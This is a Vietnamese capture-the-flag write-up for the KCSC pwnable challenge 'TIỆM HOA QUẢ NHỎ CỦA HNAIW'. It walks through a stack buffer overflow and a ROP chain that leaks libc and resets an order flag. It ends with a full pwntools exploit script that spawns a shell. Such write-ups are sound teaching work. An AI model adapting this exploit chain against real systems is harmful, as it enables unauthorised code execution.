# TIỆM HOA QUẢ NHỎ CỦA HNAIW---Write-up-----KCSC Recruitment 2027
Hướng dẫn cách giải bài TIỆM HOA QUẢ NHỎ CỦA HNAIW cho anh em mới chơi pwnable.

**Author:** Nguyễn Cao Nhân aka Nhân Sigma

**Category:** Binary Exploitation

**Date:** 22/12/2026

## 1. Mục tiêu

Đầu tiên là xem các lớp bảo mật

<img width="368" height="195" alt="image" src="https://github.com/user-attachments/assets/05bb1011-8d66-4e7a-bf45-cca1822e053b" />

Ok tiếp theo là xem bug ở đâu

```C
void __cdecl place_order()
{
  char note[64]; // [rsp+0h] [rbp-40h] BYREF

  if ( has_customer )
  {
    if ( ordered )
    {
      puts("Moi khach chi duoc dat mot don.");
    }
    else
    {
      ordered = 1;
      printf("Ghi chu don hang> ");
      getchar();
      read(0, note, 512uLL);        // BOF
      puts("Da dat hang. Cam on quy khach.");
    }
  }
  else
  {
    puts("Hay nhap ten khach hang truoc.");
  }
}

```

Bài chỉ có nhiêu đây thôi, ý tưởng đầu tiên là gọi `puts(puts@got)` để in ra **Libc** mà bài này không có `pop rdi`. Nhưng thay vào đó nó lại có `mov edi, 0x405010; jmp rax`. Vậy chỉ cần đưa giá trị `puts@got` vào `0x405010` sau đó biến `rax` thành `puts@plt` thì nó sẽ in ra **Libc**. Rồi ta sẽ ghi đè lại thằng `ordered` thành 0 rồi quay lại `place_order()` là có thêm 1 lần **BOF**. Ok bắt tay vô làm thôi

## 2. Cách thực thi

Đầu tiên là muốn đưa `puts@got` vào `0x405010` thì ta cần tìm thêm gadget. Lúc này mình tìm thấy `mov rax, qword ptr [rbp] ; ret`, `mov qword ptr [rbp], rax ; ret` và `pop rbp ; ret`

Lúc này ý tưởng sẽ là thay RBP thành `puts@got` để khi `mov rax, qword ptr [rbp] ; ret` thì rax sẽ là giá trị bên trong đó đồng thời cũng là `puts@plt`. Lúc này ta sẽ thay RBP thành `0x405010` và gọi `mov qword ptr [rbp], rax ; ret`. Khi đó thì `0x405010` đang chứa `puts@plt`

<img width="716" height="83" alt="image" src="https://github.com/user-attachments/assets/e905790d-09fd-4d62-a020-e3e3b444926d" />

Giờ thì ta sẽ gọi thẳng `mov edi, 0x405010; jmp rax` luôn.

<img width="1605" height="202" alt="image" src="https://github.com/user-attachments/assets/65cbe5b6-1e94-447a-ae95-5b8783467f1e" />

rax nó vẫn chứa `puts@plt` nên khi `jmp rax` thì nó sẽ là `jmp puts()`. Vậy là ta đã có **Libc**. Tiếp theo là ta cần sửa `ordered` lại thành 0. Ta sẽ dùng `xor eax, eax` để rax thành 0 và thay RBP thành `ordered` rồi gọi `mov qword ptr [rbp], rax ; ret`.

<img width="1161" height="137" alt="image" src="https://github.com/user-attachments/assets/72c64942-f790-4c73-a2fb-29762d14dd14" />

Lúc này `ordered` đã thành 0 rồi. Giờ chỉ cần quay lại `place_order()` là xong. Nhưng có 1 chỗ là thay vì padding là 72 thì giờ nó thành 73 rồi. Mình vẫn không hiểu tại sao nhưng có shell là được 🐧.

<img width="1001" height="245" alt="image" src="https://github.com/user-attachments/assets/472ad98d-fc2c-4ed1-a0ed-6ae1c0240a0c" />

## 3. Exploit

```Python
from pwn import *

e = ELF("chall_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-linux-x86-64.so.2")

context.binary = e

p = process('./chall_patched')
# p = remote('62.171.183.36', 30018)

pop_rbp     = 0x40115d
mov_rax_rbp = 0x401180
mov_rbp_rax = 0x401185
xor_eax     = 0x40118d
jmp_rax     = 0x4010e7
ret         = 0x40101a

place_order = 0x4011fc
order       = 0x4050a4
read        = 0x40125d

p.sendlineafter(b'> ', b'1')
p.sendlineafter(b'> ', b'A')

p.sendlineafter(b'> ', b'3')

payload = b'A' * 72
payload += p64(pop_rbp) + p64(e.got['puts'])
payload += p64(mov_rax_rbp)
payload += p64(pop_rbp) + p64(0x405010)
payload += p64(mov_rbp_rax)
payload += p64(jmp_rax)
payload += p64(xor_eax)
payload += p64(pop_rbp) + p64(order)
payload += p64(mov_rbp_rax)
payload += p64(place_order)

pause()

p.sendafter(b'Ghi chu don hang> ', payload)

p.recvuntil(b'Da dat hang. Cam on quy khach.\n')
leak_libc = u64(p.recv(6) + b'\x00\x00')
log.success(f'Leak Libc : {hex(leak_libc)}')
libc.address = leak_libc - 0x87cc0
log.success(f'Libc Base : {hex(libc.address)}')

payload = b'A' * 73
payload += p64(libc.address + 0x10f84b)
payload += p64(next(libc.search(b'/bin/sh')))
payload += p64(libc.address + 0x28a92)
payload += p64(libc.symbols['system'])

p.sendafter(b'Ghi chu don hang> ', payload)

p.interactive()
```
